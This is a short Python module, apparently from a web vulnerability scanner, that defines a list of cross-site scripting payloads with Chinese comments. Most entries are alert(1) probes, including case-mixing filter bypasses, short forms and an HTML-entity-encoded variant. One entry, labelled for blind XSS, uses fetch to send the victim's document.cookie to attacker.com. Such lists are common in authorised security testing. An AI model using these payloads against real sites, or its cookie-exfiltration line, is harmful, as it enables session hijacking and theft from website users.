"""
存放XSS Payloads
"""

HTML_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "'-alert(1)-'",
    "\"-alert(1)-\"",
    "<a href=javascript:alert(1)>click</a>",
    # 新增大小写绕过
    "<ScRiPt>alert(1)</ScRiPt>",
    "<img SrC=x OnErRoR=alert(1)>",
    # 新增短payload
    "<svg/onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    # 新增外带数据payload（用于blind xss，需配合回调服务器，暂不启用完整blind模块）
    "<script>fetch('//attacker.com?c='+document.cookie)</script>",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",  # HTML实体编码
]